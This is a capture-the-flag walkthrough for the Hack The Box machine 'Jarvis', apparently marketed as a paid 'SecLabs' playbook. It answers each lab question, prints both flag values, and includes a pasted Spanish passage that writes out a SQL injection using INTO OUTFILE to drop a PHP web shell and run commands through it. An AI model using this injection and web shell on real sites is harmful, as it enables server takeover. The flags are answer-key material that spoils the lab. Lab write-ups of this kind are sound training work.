# ⚡ SecLabs Playbook: Jarvis

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Jarvis** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Jarvis` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Jarvis?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the GET parameter on the website on TCP 80 that is vulnerable to SQL injection?

* **Observed Evidence / Output:** cod

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** How many columns are in the table being injected into?

* **Observed Evidence / Output:** 7

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

**Can the user that the website uses to connect to the DB, write files to the host file system?**

* **Observed Evidence / Output:** yes

![step_05.png](./images/step_05.png)

> 
> 
> 
> ## ✅ Paso a paso para probar `INTO OUTFILE`
> 
> ### 1. Asegúrate de que la inyección funciona
> 
> Tú ya hiciste:
> 
> ```bash
> bash
> CopiarEditar
> http://10.10.10.143/room.php?cod=4 UNION SELECT 1,2,3,4,5,6,7-- -
> 
> ```
> 
> Si eso devuelve contenido, puedes pasar al siguiente paso.
> 
> ---
> 
> ### 2. Prueba `INTO OUTFILE` para escribir un archivo
> 
> **Ejemplo:**
> 
> ```bash
> bash
> CopiarEditar
> http://10.10.10.143/room.php?cod=4 UNION SELECT 1,2,"<?php system($_GET['cmd']); ?>",4,5,6,7 INTO OUTFILE '/var/www/html/shell.php'-- -
> 
> ```
> 
> **¿Qué hace esto?**
> 
> - Intenta escribir un archivo `shell.php` con contenido PHP (`<?php system($_GET['cmd']); ?>`) en `/var/www/html/`.
> - Si tiene éxito, luego podrás acceder con:
> 
> ```
> bash
> CopiarEditar
> http://10.10.10.143/shell.php?cmd=id
> 
> ```
> 

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What is the full path of the directory that serves as the web root?

* **Observed Evidence / Output:** /var/www/html

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What programming language is this website written in?

* **Observed Evidence / Output:** php

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What user is the website running as?

* **Observed Evidence / Output:** www-data

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the full path to the Python script that www-data can run as the pepper user without a password?

* **Observed Evidence / Output:** /var/www/Admin-Utilities/simpler.py

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What Python function in `simpler.py` is used to execute a command on the operating system?

* **Observed Evidence / Output:** os.system

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

**Submit the flag located in the pepper user's home directory.**

* **Observed Evidence / Output:** c90f7d53d3dfa887fc471f9522055383

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What is the full path to the SetUID binary owned by the root user and the pepper group on Jarvis?

* **Observed Evidence / Output:** /bin/systemctl

![step_14.png](./images/step_14.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 6dfae8cbc7751394e0ef58e91fcc7e7b

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
